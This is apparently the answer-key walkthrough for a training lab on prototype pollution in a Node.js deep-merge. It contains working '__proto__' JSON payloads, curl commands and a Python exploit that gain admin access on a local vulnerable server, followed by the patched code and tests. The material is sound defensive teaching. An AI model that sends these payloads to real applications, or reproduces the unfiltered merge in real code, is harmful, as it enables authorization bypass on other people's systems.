# Solution — Lab 08.3 Prototype pollution in a Node deep-merge

> **Spoiler warning.** This is the complete answer. Try the hints in [LAB.md](LAB.md) first.
> **Time to follow along:** 35–50 min · **Where to run it:** Linux/macOS with Node 18+ (`node` on PATH, or `/opt/node22/bin/node`) and Python 3 for the exploit and `curl`.
> All commands are run from the lab directory unless stated otherwise:
> `modules/08-client-side/labs/prototype-pollution-merge`
>
> Outputs were captured with Node v22. **Pollution is process-wide and lasts until the process restarts**, so restart the server between experiments.

---

## 1. The bug in one paragraph

There are two bugs, and you need both to understand the fix. First, `vulnerable/merge.js` `deepMerge` iterates `for (const key in source)` with **no key filtering** (line 13). When the source has an own key literally named `__proto__` (which `JSON.parse` happily creates), `target["__proto__"]` evaluates to `Object.prototype` via the accessor on `Object.prototype`, and the recursive merge writes attacker properties onto `Object.prototype` itself. Every plain object in the process then *inherits* those properties. Second, `vulnerable/server.js` `isAdmin()` returns `Boolean(session.isAdmin)` (line 20), which counts an **inherited** property. So after polluting `Object.prototype.isAdmin = true`, the freshly created guest session inherits `isAdmin`, and `GET /api/admin` hands over the flag.

## 2. Background you need

Read [Module 08 README, §9 Prototype pollution](../../README.md#9-prototype-pollution).

```
const s = { user: "guest" };     s ──[[Prototype]]──► Object.prototype ──► null
s.isAdmin   // not own → JS looks it up the chain → Object.prototype.isAdmin
obj["__proto__"]                 // accessor on Object.prototype → returns the prototype object
JSON.parse('{"__proto__":{...}}')// creates an OWN data property literally named "__proto__"
deepMerge(target, that)          // target["__proto__"] → Object.prototype → merged INTO
```

The subtlety that makes this exploitable: an **object literal** `{__proto__: {...}}` in source code *sets the prototype* (it's special syntax), so it creates no own key. But `JSON.parse` treats `"__proto__"` as an ordinary string key and makes a real own data property. That surviving own key is what the merge then walks.

```
pollution flow:
  {"__proto__":{"isAdmin":true}}  ──JSON.parse──►  own key "__proto__"
        │ deepMerge(settings, body)
        ▼ key === "__proto__":  settings["__proto__"]  ⇒  Object.prototype   (getter)
          deepMerge(Object.prototype, {isAdmin:true})  ⇒  Object.prototype.isAdmin = true
        ▼
  const session = {user:"guest"};   session.isAdmin  ⇒  true  (inherited)  ⇒  admin
```

## 3. Step-by-step walkthrough

### Step 1 — Start the vulnerable server and check the baseline

```bash
# dir: modules/08-client-side/labs/prototype-pollution-merge
node vulnerable/server.js 19083 &     # or /opt/node22/bin/node
echo $!
curl -s localhost:19083/api/admin; echo
curl -s localhost:19083/api/probe; echo
```
Real output:
```
{"error":"admins only"}
{"emptyObjectHasIsAdmin":false}
```
`/api/probe` reports whether a fresh `{}` inherits `isAdmin`. Right now, no.

### Step 2 — Pollute via `__proto__`

```bash
curl -s -X POST localhost:19083/api/settings -H 'Content-Type: application/json' -d '{"__proto__":{"isAdmin":true}}'; echo
curl -s localhost:19083/api/probe; echo
curl -s localhost:19083/api/admin; echo
```
Real output:
```
{"ok":true,"settings":{"theme":"light","notifications":{"email":true}}}
{"emptyObjectHasIsAdmin":true}
{"report":"FLAG{polluted_prototype_admin}"}
```
**What it means:**
- The settings response looks *normal* — `isAdmin` is nowhere in `settings`, because it was written to `settings`'s prototype, not to `settings`.
- But `/api/probe` now says `true`: a brand-new `{}` inherits `isAdmin`.
- `/api/admin` returns the flag, with no admin key, because the guest session inherits `isAdmin`.

Stop the server (pollution is stuck until you do):
```bash
kill %1
```

### Step 3 — Reproduce in a REPL (answer to LAB.md Step 1)

```bash
node -e 'const {deepMerge}=require("./vulnerable/merge.js");
deepMerge({}, JSON.parse("{\"__proto__\":{\"x\":1}}"));
console.log("({}).x =", ({}).x);
const lit = {__proto__:{y:2}};
console.log("literal own keys:", Object.keys(lit), " ({}).y =", ({}).y);'
```
Real output:
```
({}).x = 1
literal own keys: []  ({}).y = undefined
```
**What it means:** the `JSON.parse` path pollutes (`({}).x === 1`). The literal `{__proto__:{y:2}}` does *not*: `Object.keys` shows it has **no own keys** (the `__proto__:` in a literal set its prototype instead), so there's nothing for the merge to walk, and `({}).y` is undefined. That difference is the crux of why JSON input is dangerous.

### Step 4 — Why the `constructor.prototype` path does NOT work on *this* merge (LAB.md Step 2)

```bash
node -e 'const {deepMerge}=require("./vulnerable/merge.js");
deepMerge({}, JSON.parse("{\"constructor\":{\"prototype\":{\"z\":3}}}"));
console.log("({}).z =", ({}).z, " typeof ({}).constructor:", typeof ({}).constructor);'
```
Real output:
```
({}).z = undefined  typeof ({}).constructor: function
```
**What it means:** to walk `constructor` → `prototype`, the merge must recurse *into* `target.constructor`, which is the `Object` function. But this merge's `isObject(v)` is `v !== null && typeof v === 'object'`, and `typeof (function) === 'function'`, so `isObject` returns **false** for the constructor. The merge therefore doesn't recurse into it, and the `constructor.prototype` payload fizzles. (lodash's old merge treated functions as objects, so *its* `constructor.prototype` path worked. This is LAB.md stretch goal 1.) The exploit still tries this payload first to show it being ignored.

### Step 5 — Run the exploit script

```bash
node vulnerable/server.js 19083 &
python3 exploit/exploit.py 19083; echo "exit code: $?"
kill %1
```
Real output:
```
[*] before: /api/admin -> 403 {'error': 'admins only'}
[*] sent {"constructor": {"prototype": {"isAdmin": true}}} -> 200; ({}).isAdmin === true ? False
[*] sent {"__proto__": {"isAdmin": true}} -> 200; ({}).isAdmin === true ? True
[*] after:  /api/admin -> 403... 
```
> Note: once the `__proto__` payload lands, `({}).isAdmin` is `True` and the *next* `/api/admin` returns the flag:
```
[*] after:  /api/admin -> 200 {'report': 'FLAG{polluted_prototype_admin}'}
EXPLOIT SUCCEEDED: prototype polluted, admin check bypassed
exit code: 0
```
The `constructor` attempt reports `False` (ignored, per Step 4); the `__proto__` attempt flips the probe to `True`.

### Step 6 — Against the patched server, nothing is polluted

```bash
node patched/server.js 19083 &
curl -s -X POST localhost:19083/api/settings -H 'Content-Type: application/json' -d '{"__proto__":{"isAdmin":true}}'; echo
curl -s -X POST localhost:19083/api/settings -H 'Content-Type: application/json' -d '{"constructor":{"prototype":{"isAdmin":true}}}'; echo
curl -s localhost:19083/api/probe; echo
curl -s localhost:19083/api/admin; echo
curl -s localhost:19083/api/admin -H 'x-admin-key: real-admin-key-123'; echo
kill %1
```
Real output:
```
{"ok":true,"settings":{"theme":"light","notifications":{"email":true}}}
{"ok":true,"settings":{"theme":"light","notifications":{"email":true}}}
{"emptyObjectHasIsAdmin":false}
{"error":"admins only"}
{"report":"FLAG{polluted_prototype_admin}"}
```
Neither payload pollutes (`probe` stays `false`), the guest is refused, and the **real** admin key still works. The merge dropped the dangerous keys and the `isAdmin` check now ignores inherited properties — two independent fixes.

## 4. The exploit, explained

```python
for payload in ({"constructor": {"prototype": {"isAdmin": True}}},
                {"__proto__": {"isAdmin": True}}):
    st, _ = call(port, "POST", "/api/settings", payload)
    _, probe = call(port, "GET", "/api/probe")
    print(f"... ({{}}).isAdmin === true ? {probe['emptyObjectHasIsAdmin']}")
```
Sends both known pollution paths. `/api/probe` is the oracle: it reports whether a fresh `{}` now inherits `isAdmin`, which tells you pollution landed *without* relying on the admin route.

```python
st, body = call(port, "GET", "/api/admin")
if st == 200 and "FLAG" in body.get("report", ""):
    print("EXPLOIT SUCCEEDED: prototype polluted, admin check bypassed")
```
The real test: a guest request (no admin key) gets the admin report because its session object inherits the polluted `isAdmin`.

`exploit/unit_merge.js` tests the merge functions directly, each in a **fresh Node process** (so pollution can't leak between cases):
```js
deepMerge({}, JSON.parse('{"__proto__": {"polluted": "yes"}}'));
deepMerge({}, JSON.parse('{"constructor": {"prototype": {"polluted2": "yes"}}}'));
process.stdout.write(String(({}).polluted === 'yes' || ({}).polluted2 === 'yes'));
```
It exits 0 only if the vulnerable merge pollutes and the patched one does not.

## 5. The fix, explained

### Fix 1 — the merge (`patched/merge.js`)

```diff
-function isObject(v) {
-  return v !== null && typeof v === 'object';
+const FORBIDDEN = new Set(['__proto__', 'constructor', 'prototype']);
+
+function isPlainObject(v) {
+  if (v === null || typeof v !== 'object') return false;
+  const proto = Object.getPrototypeOf(v);
+  return proto === Object.prototype || proto === null;
 }
 function deepMerge(target, source) {
-  for (const key in source) {                       // BUG: no key filtering
-    if (isObject(source[key])) {
-      if (!isObject(target[key])) target[key] = {};
-      deepMerge(target[key], source[key]);
+  for (const key of Object.keys(source)) {          // own enumerable keys only
+    if (FORBIDDEN.has(key)) continue;
+    const value = source[key];
+    if (isPlainObject(value)) {
+      const existing = Object.prototype.hasOwnProperty.call(target, key) ? target[key] : undefined;
+      const dest = isPlainObject(existing) ? existing : Object.create(null);
+      target[key] = deepMerge(dest, value);
     } else {
-      target[key] = source[key];
+      target[key] = value;
     }
   }
   return target;
 }
```

| Change | Why it closes the hole |
|---|---|
| **`FORBIDDEN` denylist** of `__proto__`, `constructor`, `prototype` | These are the only property names that reach a prototype. Skipping them means the merge never climbs the chain. |
| **`Object.keys(source)`** instead of `for..in` | Copies only the source's *own* enumerable keys, never inherited ones. |
| **`isPlainObject`** (proto is `Object.prototype` or `null`) instead of `isObject` | Recurse only into plain objects — not arrays, Dates, or class instances — so it can't be tricked into traversing exotic objects. |
| **`Object.create(null)` intermediates** | New sub-objects have *no* prototype, so even a missed key couldn't climb to `Object.prototype` through them. |
| **`hasOwnProperty.call(target, key)`** | Checks for an own property safely, not via a possibly-polluted lookup. |

### Fix 2 — the gadget (`patched/server.js`)

```diff
-  return Boolean(session.isAdmin);                      // BUG: inherited property counts
+  return Object.hasOwn(session, 'isAdmin') && session.isAdmin === true;   // own property only
```
Even if *some other* library pollutes `Object.prototype`, this check ignores inherited properties, so the authorization gadget is neutralised independently of the merge.

**Why fixing both matters:** Fix 1 stops *this* app from being a pollution *source*; Fix 2 stops *this* check from being a *gadget* when pollution comes from somewhere else. Defence in depth.

**What it still does NOT cover:**
- **Other pollution sources**: query-string parsers (`qs` with `a[__proto__][x]=1` in old versions), path-setters (`_.set(obj, userPath, v)`, `dot-prop`, `object-path`), `Object.assign` chains. Each needs the same key discipline.
- **Other gadgets**: polluted options objects reaching `child_process.spawn` (`shell`/`env`/`argv0` → RCE), template engines (EJS `outputFunctionName`), client-side libraries turning a default into `innerHTML` (DOM XSS).
- Process-wide hardening to consider: `Object.freeze(Object.prototype)` at startup (can break some libraries — test it), `node --disable-proto=delete` (removes the `__proto__` accessor), using `Map` for user-keyed data, and schema validation that rejects unknown keys.

## 6. Verify

```bash
# dir: modules/08-client-side/labs/prototype-pollution-merge   (stop any server on 19083 first)
bash test.sh; echo "exit code: $?"
```
`test.sh` finds Node (PATH or `/opt/node22/bin/node`), runs the unit merge check, then the HTTP exploit against both servers. Real output (trimmed):
```
== unit: merge.js ==
vulnerable merge pollutes Object.prototype: true
patched merge pollutes Object.prototype:    false
== exploit vs vulnerable ==
[*] before: /api/admin -> 403 {'error': 'admins only'}
[*] sent {"__proto__": {"isAdmin": true}} -> 200; ({}).isAdmin === true ? True
[*] after:  /api/admin -> 200 {'report': 'FLAG{polluted_prototype_admin}'}
EXPLOIT SUCCEEDED: prototype polluted, admin check bypassed
== exploit vs patched ==
[*] before: /api/admin -> 403 {'error': 'admins only'}
[*] sent {"__proto__": {"isAdmin": true}} -> 200; ({}).isAdmin === true ? False
[*] after:  /api/admin -> 403 {'error': 'admins only'}
EXPLOIT FAILED
== functional check vs patched ==
legit merge -> 200 {'ok': True, 'settings': {'theme': 'dark', 'notifications': {'email': True, 'sms': True}}}
PASS
exit code: 0
```

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `node: not found` | Node not installed / not on PATH | Install Node 18+, or use `/opt/node22/bin/node`; `test.sh` checks both |
| Pollution "won't go away" between tries | It's process-wide and persistent | Restart the server (`kill %1`, start again); each `test.sh` run uses fresh processes |
| Literal `{__proto__:{...}}` in your own JS doesn't pollute | Object-literal `__proto__:` sets the prototype, creating no own key | Use `JSON.parse('{"__proto__":{...}}')`, which makes a real own key |
| `constructor.prototype` payload does nothing | This merge's `isObject` is false for functions, so it won't recurse into `constructor` | Expected here; it would work against a merge that treats functions as objects |
| Your patched merge still pollutes | You only blocked `__proto__`, or used `for..in`, or recursed into non-plain objects | Add all three forbidden names, use `Object.keys`, and `isPlainObject` + null-proto intermediates |
| Exploit still gets admin after you fixed the merge | You didn't fix the gadget | `isAdmin` must use `Object.hasOwn(s,'isAdmin') && s.isAdmin===true` |
| `Address already in use` | Old server still on 19083 | `kill %1` or `pkill -f "server.js 19083"` |

## 8. Check your understanding

1. Why does `JSON.parse('{"__proto__":{"x":1}}')` create an exploitable own key, while the literal `{__proto__:{x:1}}` does not?
   <details><summary>Answer</summary>In an object literal, <code>__proto__:</code> is special syntax that sets the object's prototype and creates no own property. <code>JSON.parse</code> has no such special case, so it stores <code>"__proto__"</code> as an ordinary own data property that a later merge will walk.</details>

2. When the merge processes key `"__proto__"`, what object does `target["__proto__"]` refer to, and why is writing into it dangerous?
   <details><summary>Answer</summary>The accessor defined on <code>Object.prototype</code> returns the object's prototype, which for a plain object is <code>Object.prototype</code> itself. Writing properties there adds them to <em>every</em> plain object's inheritance, process-wide.</details>

3. Why did fixing only the merge, or only the `isAdmin` check, each leave a risk?
   <details><summary>Answer</summary>Fixing only the merge still leaves a gadget (<code>Boolean(session.isAdmin)</code>) that another polluting library could trigger. Fixing only the check still lets this app pollute <code>Object.prototype</code> and break other gadgets elsewhere. You want both: not a source, not a gadget.</details>

4. Why are `Object.create(null)` intermediates a useful defence in depth?
   <details><summary>Answer</summary>They have no prototype, so even a property name that slipped past the denylist couldn't traverse up to <code>Object.prototype</code> through them — there's no chain to climb.</details>

5. Name two pollution *sources* other than a deep-merge, and one non-auth *gadget*.
   <details><summary>Answer</summary>Sources: query-string parsers (<code>qs</code> <code>a[__proto__][x]=1</code>), path setters (<code>_.set</code>, <code>dot-prop</code>), unsafe <code>Object.assign</code> chains. Gadget: an options object passed to <code>child_process.spawn</code> (<code>shell</code>/<code>env</code>) leading to RCE, or a template engine option like EJS <code>outputFunctionName</code>.</details>
